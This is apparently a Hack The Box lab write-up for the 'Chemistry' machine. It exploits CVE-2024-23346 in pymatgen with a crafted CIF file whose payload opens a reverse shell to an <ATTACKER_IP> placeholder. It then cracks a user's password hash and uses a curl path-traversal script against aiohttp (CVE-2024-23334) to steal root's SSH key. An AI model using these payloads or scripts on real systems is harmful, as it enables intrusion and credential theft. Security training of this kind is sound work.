
# Hack The Box — Chemistry Write-up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Chemistry  
**Difficulty:** Easy  
**Operating System:** Linux

## 1. Introduction

Chemistry is an Easy-rated Linux machine that focuses on exploiting vulnerable file-processing functionality and an outdated internal web application.

The initial attack surface consists of SSH and a web application called Chemistry CIF Analyzer. After registering an account, I investigated how the application processed Crystallographic Information Files (CIF). This led me to CVE-2024-23346, a code-execution vulnerability in the `pymatgen` Python library.

By submitting a specially crafted CIF file, I obtained an initial shell on the machine. Further enumeration revealed a database containing password hashes, which allowed me to recover credentials for the `rosa` account.

After switching to `rosa`, I discovered an internal web service running on port 8080. The service used an outdated version of `aiohttp`, affected by CVE-2024-23334. Exploiting its path traversal vulnerability allowed me to retrieve the root user's SSH private key and obtain root access.

## 2. Initial Reconnaissance

I started with an Nmap scan to identify open ports and determine which services were exposed.

### Nmap Scan

```bash
iamwhoiam@stp369:~$ mkdir -p ~/HTB/Chemistry/scan

iamwhoiam@stp369:~$ nmap -sC -sV -A -T4 10.10.11.96 -oN ~/HTB/Chemistry/scan/normal.scan
```

The scan identified two interesting TCP ports:

| Port | Service | Information |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 |
| 5000 | HTTP | Werkzeug 3.0.3 / Python 3.9.5 |

The HTTP service returned a page titled **Chemistry CIF Analyzer**. It provided options to register an account and upload CIF files for analysis.

The server banner indicated that the application was built using Werkzeug, a Python WSGI library commonly used with Flask applications.

This gave me an initial direction for web application enumeration.

## 3. Web Application Enumeration

I opened the application in my browser:

```text
http://10.10.11.96:5000
```

The homepage introduced the Chemistry CIF Analyzer and provided two options:

- Login
- Register

I registered a new account and logged in to explore the application's functionality.

After authentication, I reached the dashboard, where I found a sample CIF file and an upload feature.

Before testing the upload functionality, I wanted to understand the file format accepted by the application.

### Understanding CIF Files

A Crystallographic Information File (CIF) is a text-based format used to represent crystal structure information. It is commonly used in chemistry, crystallography, and materials science.

A typical CIF file contains several types of information:

1. **Metadata:** General information describing the crystal structure.
2. **Unit Cell Parameters:** The dimensions and angles of the unit cell.
3. **Space Group:** Information describing the crystal's symmetry.
4. **Atomic Coordinates:** The positions of atoms within the unit cell.
5. **Occupancy Values:** Information about how completely atomic positions are occupied.

### Examining the Sample CIF

The dashboard provided a sample file that I downloaded and inspected.

The sample contained unit-cell parameters, space-group information, and atomic coordinates.

For example, a cubic unit cell with dimensions of 10 Å has the following parameters:

- `a = 10`
- `b = 10`
- `c = 10`
- `alpha = 90`
- `beta = 90`
- `gamma = 90`

The atomic positions were represented using fractional coordinates. For example, an atom at `(0.5, 0.5, 0.5)` is positioned halfway along each unit-cell axis.

Understanding the structure of the file was important because the application passed uploaded CIF data to a Python library for processing.

## 4. Identifying CVE-2024-23346

While researching vulnerabilities related to CIF parsing, I found **CVE-2024-23346**, an arbitrary code execution vulnerability affecting the `pymatgen` Python library.

The vulnerable functionality was associated with:

```text
JonesFaithfulTransformation.from_transformation_str()
```

The affected implementation used Python's `eval()` to process transformation strings without safely restricting the input.

Because the application processed uploaded CIF files using `pymatgen`, a maliciously crafted CIF file could potentially execute Python code during parsing.

This provided a possible route to remote code execution.

## 5. Exploiting the CIF Parser

I prepared a modified CIF file containing a malicious transformation string.

The payload used Python object introspection to locate the `BuiltinImporter`, load the `os` module, and execute a shell command.

### Preparing the Malicious CIF

The following content illustrates the structure of the file used during the test. Replace `<ATTACKER_IP>` with the actual IP address of the attacking machine's HTB VPN interface.

```text
data_Exploit

_cell_length_a    10.00000
_cell_length_b    10.00000
_cell_length_c    10.00000
_cell_angle_alpha 90.00000
_cell_angle_beta  90.00000
_cell_angle_gamma 90.00000

_symmetry_space_group_name_H-M 'P 1'

loop_
_atom_site_label
_atom_site_fract_x
_atom_site_fract_y
_atom_site_fract_z
_atom_site_occupancy

H 0.00000 0.00000 0.00000 1
O 0.50000 0.50000 0.50000 1

_space_group_magn.transform_BNS_Pp_abc 'a,b,[d for d in ().__class__.__mro__[1].__getattribute__(* [().__class__.__mro__[1]]+["__sub"+"classes__"])() if d.__name__ == "BuiltinImporter"][0].load_module("os").system("/bin/bash -c '\''sh -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'\''");0,0,0'

_space_group_magn.number_BNS 62.448
_space_group_magn.name_BNS "P n' m a'"
```

Save the content as:

```text
exploit.cif
```

**Note:** The transformation-string syntax and quoting must be preserved carefully. If the parser rejects the file, verify the CIF syntax and the payload against the vulnerable `pymatgen` version.

### Starting the Reverse Shell Listener

Before uploading the malicious file, I started a Netcat listener on my attacking machine.

```bash
iamwhoiam@stp369:~$ nc -lvnp 4444
```

The listener waits for an incoming connection on port `4444`.

### Uploading the Malicious File

I returned to the Chemistry dashboard and uploaded `exploit.cif`.

When the application processed the file, the vulnerable parsing functionality executed the embedded command. The target then connected back to my Netcat listener.

After the connection was established, I checked the current identity:

```bash
app@chemistry:~$ id
```

This confirmed that I had obtained an initial shell as a low-privileged application user.

## 6. Post-Exploitation Enumeration

With the initial shell established, I started exploring the filesystem and looking for configuration files, stored credentials, and other useful information.

During directory enumeration, I discovered an `instance` directory containing a file named:

```text
database.db
```

Since SQLite databases are frequently used by Flask applications, I investigated its contents.

### Examining the Database

I first checked the available database tables:

```bash
app@chemistry:~$ sqlite3 instance/database.db ".tables"
```

I then examined the table structure:

```bash
app@chemistry:~$ sqlite3 instance/database.db ".schema"
```

After identifying the relevant user table, I queried its stored records:

```bash
app@chemistry:~$ sqlite3 instance/database.db "SELECT * FROM user;"
```

The database contained user information, including password hashes.

One of the accounts belonged to `rosa`.

This was an interesting finding because recovering the password could provide a more useful account for further system enumeration.

## 7. Recovering Rosa's Password

I extracted the relevant password hash and saved it into a file on my attacking machine for offline analysis.

After identifying the hash format, I used John the Ripper with the RockYou wordlist.

```bash
iamwhoiam@stp369:~$ john --wordlist=/usr/share/wordlists/rockyou.txt rosa_hash.txt
```

To display the recovered password:

```bash
iamwhoiam@stp369:~$ john --show rosa_hash.txt
```

The password was recovered:

```text
rosa:unicorniosrosados
```

With these credentials, I could attempt to access the machine through SSH.

## 8. SSH Access as Rosa

I connected to the target using the recovered credentials:

```bash
iamwhoiam@stp369:~$ ssh rosa@10.10.11.96
```

After entering the recovered password, I obtained an interactive SSH session.

```bash
rosa@chemistry:~$ id
```

I checked whether the account had any direct sudo privileges:

```bash
rosa@chemistry:~$ sudo -l
```

The account did not have useful sudo permissions.

Therefore, I continued with local enumeration to identify processes and services that might provide another route to privilege escalation.

## 9. Discovering the Internal Web Application

I inspected the running processes:

```bash
rosa@chemistry:~$ ps aux
```

Among the running processes, I noticed an unusual Python application:

```text
/usr/bin/python3.9 /opt/monitoring_site/app.py
```

The process was running with root privileges, which made it worth investigating.

Next, I checked the active TCP connections and listening ports:

```bash
rosa@chemistry:~$ ss -lntp
```

The output revealed that another service was listening locally on port `8080`.

Since the service was not directly exposed through the target's external interface, I decided to access it using SSH port forwarding.

## 10. Accessing the Internal Service

I opened a new terminal on my attacking machine and created an SSH tunnel.

```bash
iamwhoiam@stp369:~$ ssh -L 8080:127.0.0.1:8080 rosa@10.10.11.96
```

This forwarded port `8080` on my local machine to port `8080` on the target.

I could now access the internal application through:

```text
http://127.0.0.1:8080
```

I browsed the available pages, but there was no obvious functionality that immediately revealed a way forward.

I then used WhatWeb to identify the technologies used by the internal application.

```bash
iamwhoiam@stp369:~$ whatweb http://127.0.0.1:8080
```

The response identified:

```text
aiohttp/3.9.1
```

This indicated that the internal service was built using the Python `aiohttp` framework.

## 11. Identifying CVE-2024-23334

After identifying the framework and version, I researched known vulnerabilities affecting `aiohttp`.

I found **CVE-2024-23334**, a path traversal vulnerability affecting certain `aiohttp` static-file configurations.

The vulnerability can allow an unauthenticated attacker to access files outside the intended static directory when the application is configured in a vulnerable way.

Because the internal application was using `aiohttp/3.9.1`, I investigated whether this vulnerability could be used to retrieve sensitive files.

The most interesting target was the root user's SSH private key:

```text
/root/.ssh/id_rsa
```

Retrieving this key could potentially provide direct SSH access as root.

## 12. Exploiting the Path Traversal Vulnerability

I prepared a small Bash script to test different directory traversal depths.

The script uses `curl --path-as-is` to prevent curl from normalizing the traversal path before sending the request.

### Exploit Script

```bash
#!/bin/bash

url="http://127.0.0.1:8080"
payload="/assets/"
file="root/.ssh/id_rsa"

for ((i=0; i<15; i++)); do
    payload+="../"

    echo "[+] Trying: $payload$file"

    status_code=$(curl --path-as-is -s -o /dev/null -w "%{http_code}" "$url$payload$file")

    echo "[+] HTTP Status: $status_code"

    if [[ "$status_code" == "200" ]]; then
        echo "[+] Possible file disclosure!"
        curl -s --path-as-is "$url$payload$file"
        break
    fi
done
```

The important parts of the script are:

- `url` specifies the locally forwarded web application.
- `payload` starts from the application's `/assets/` directory.
- `file` identifies the sensitive file being requested.
- The loop adds additional `../` sequences to test different traversal depths.
- `--path-as-is` preserves the traversal path in the HTTP request.
- A successful HTTP response causes the script to print the returned content.

I saved the script as:

```text
aiohttp_exploit.sh
```

Then made it executable:

```bash
iamwhoiam@stp369:~$ chmod +x aiohttp_exploit.sh
```

With the SSH tunnel still running, I executed it:

```bash
iamwhoiam@stp369:~$ ./aiohttp_exploit.sh
```

When the vulnerable endpoint returned the requested file, the response contained the root user's SSH private key.

**Note:** An HTTP status code of `200` alone does not prove that the response contains the private key. Check the returned content and confirm that it has the expected OpenSSH private-key format.

## 13. Obtaining Root Access

I saved the recovered private key into a file on my attacking machine.

For example:

```bash
iamwhoiam@stp369:~$ nano root_id_rsa
```

After pasting the complete private key, I restricted its permissions because SSH rejects private keys that are accessible to other users.

```bash
iamwhoiam@stp369:~$ chmod 600 root_id_rsa
```

I then used the key to connect to the target as root:

```bash
iamwhoiam@stp369:~$ ssh -i root_id_rsa root@10.10.11.96
```

Once connected, I verified the current user:

```bash
root@chemistry:~# id
```

The output confirmed root-level access.

Finally, I retrieved the root flag:

```bash
root@chemistry:~# cat /root/root.txt
```
![](images/2.png)

## 14. Conclusion

The Chemistry machine demonstrates how vulnerabilities in file-processing libraries and internal web services can be chained to compromise a Linux system.

The complete attack path involved:

1. Scanning the target and identifying SSH and the CIF Analyzer web application.
2. Registering an account and investigating CIF file processing.
3. Identifying the vulnerable `pymatgen` library and CVE-2024-23346.
4. Crafting a malicious CIF file to obtain an initial shell.
5. Enumerating the filesystem and discovering the application's SQLite database.
6. Recovering the password for the `rosa` account.
7. Logging in through SSH and examining local processes.
8. Finding the root-running internal `aiohttp` application.
9. Forwarding the internal service using SSH tunnelling.
10. Exploiting CVE-2024-23334 to retrieve the root SSH private key.
11. Using the recovered key to obtain root access.

The main takeaway is that uploaded files should never be treated as trusted input. Libraries that parse complex file formats must be kept up to date, and internal services should be protected against vulnerable path handling and unnecessary exposure of sensitive files.
